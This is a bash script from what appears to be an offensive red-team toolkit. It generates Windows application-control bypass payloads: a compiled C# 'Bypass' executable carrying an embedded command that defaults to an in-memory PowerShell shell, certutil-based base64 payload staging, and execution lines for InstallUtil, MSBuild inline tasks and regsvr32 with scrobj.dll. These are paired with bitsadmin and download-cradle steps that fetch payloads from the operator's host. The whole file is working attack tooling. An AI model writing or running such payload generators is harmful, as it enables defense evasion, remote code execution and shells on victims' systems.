#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

compile_bypass() {
    if [[ -z $target_src_dir ]]; then
        target_src_dir="Bypass"
    fi
    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        get_powershell_interactive_shell_memory
    fi
    echo "cmd=$cmd"
    cmd=$(escape_sed "$cmd")
    if [[ -d $target_src_dir ]]; then
        rm -rf "$target_src_dir/"
    fi
    cp -rf $SCRIPTDIR/../cs/Bypass $target_src_dir
    sed -i -E 's/\{cmd\}/'"$cmd"'/g' $target_src_dir/Program.cs
    if [[ ! -f $target_src_dir/$target_src_dir.csproj ]]; then
        mv $target_src_dir/Bypass.csproj $target_src_dir/$target_src_dir.csproj
    fi
    if [[ -z $bypass_target_output_format ]]; then
        bypass_target_output_format="Exe"
    fi
    sed -i -E 's/Exe/'"$bypass_target_output_format"'/g' $target_src_dir/$target_src_dir.csproj
    if [[ ! -f $target_src_dir/Program.cs ]]; then
        echo "Source file does not exist: $target_src_dir/Program.cs"
        return 1
    fi
    build_dotnet "$target_src_dir"
    unzip -o "$target_zip_file"
    output_cmd=$(generate_windows_download "$target_build_dir/Bypass.exe" "$temp_dir\\Bypass.exe")  
    echo "$output_cmd"
}

encode_certutil() {
    local input_file=$1
    if [[ -z $input_file ]]; then
        echo "Input file is not specified"
        return 1
    fi
    if [[ ! -f $input_file ]]; then
        echo "Input file does not exist: $input_file"
        return 1
    fi
    local encoded_file=$(base64 -w0 "$input_file")
    local encoded_filename=""$input_file".b64"
    echo "$encoded_file" > "$encoded_filename"

    output_cmd=$(generate_windows_download "$encoded_filename" "$temp_dir\\$(basename "$encoded_filename")")
    output_cmd+="certutil -decode $temp_dir\\$(basename "$encoded_filename") $temp_dir\\$(basename "$input_file");"
    echo "$output_cmd"
}

get_installutil_command() {
    local input_file=$1
    local target_architecture_framework=Framework
    if [[ $target_architecture == "x86" ]]; then
        target_architecture_framework="Framework"
    else
        target_architecture_framework="Framework64"
    fi
    local installutil_additional_ccommands_local=""
    if [[ ! -z $installutil_additional_ccommands ]]; then
        installutil_additional_ccommands_local="$installutil_additional_ccommands"
    fi
    output_cmd="C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false $installutil_additional_ccommands_local /U $input_file"
    echo "$output_cmd"
}

get_installutil_bypass() {
    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        get_powershell_interactive_shell_memory
        echo "$cmd" > bypass_cmd.txt
        cmd+=$(generate_iwr_cradle "bypass_cmd.txt")
    fi
    local command=""
    compile_bypass
    encode_certutil "build/$target_src_dir.exe"
    command+="$output_cmd"
    echo "command=$command"
    get_installutil_command "$temp_dir\\$target_src_dir.exe"
    command+="$output_cmd"
    output_cmd="$command"
}

get_msbuild_bypass_dll() {
    if [[ ! -z $dll_name ]] && [[ -f $dll_name ]]; then
        echo "Using existing $dll_name" 
    else        
        build_conty_dll
    fi
    if [[ ! -f $dll_name ]]; then
        echo "DLL not found: $dll_name"
        return 1
    fi
    if [[ -z $target_architecture ]]; then
        target_architecture="x86"
    fi    
    echo "target_architecture=$target_architecture"
    base64_payload=$(base64 -w0 "$dll_name")
    base64_payload=$(escape_sed "$base64_payload")
    bypass_file="bypass_dll_${host_ip}_${host_port}.xml"
    cp $SCRIPTDIR/../xml/bypass_dll.xml "$bypass_file"
    sed -i -E 's/\{base64_payload\}/'"$base64_payload"'/g' "$bypass_file"
    sed -i -E 's/\{class_name\}/MainClass/g' "$bypass_file"
    sed -i -E 's/\{method_name\}/Main/g' "$bypass_file"
    windows_download_type="bitsadmin"
    set_windows_temp_dir
    generate_windows_download "$bypass_file" "$bypass_file"
    local target_architecture_framework
    if [[ $target_architecture == "x86" ]]; then
        target_architecture_framework="Framework"
    else
        target_architecture_framework="Framework64"
    fi
    echo "C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\MSBuild.exe $temp_dir\\$bypass_file"
       
}

get_msbuild_bypass_powershell() {
    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        set_powershell_interactive_shell_memory
        echo "cmd=$cmd"
    fi
    base64_payload=$(echo "$cmd" | base64 -w0)
    bypass_file="bypass_powershell_${host_ip}_${host_port}.xml"
    cp $SCRIPTDIR/../xml/bypass_powershell.xml "$bypass_file"
    sed -i -E 's/\{base64_payload\}/'"$base64_payload"'/g' "$bypass_file"
    windows_download_type="bitsadmin"
    generate_windows_download "$bypass_file" 
    local target_architecture_framework
    if [[ $target_architecture == "x86" ]]; then
        target_architecture_framework="Framework"
    else
        target_architecture_framework="Framework64"
    fi
    echo "C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\MSBuild.exe $temp_dir\\$bypass_file"

}

get_regsvr32_bypass() {

    encode_certutil "$dll_name"
    echo "regsvr32 /s /n /u /i:$temp_dir\\$(basename "$dll_name") scrobj.dll"
}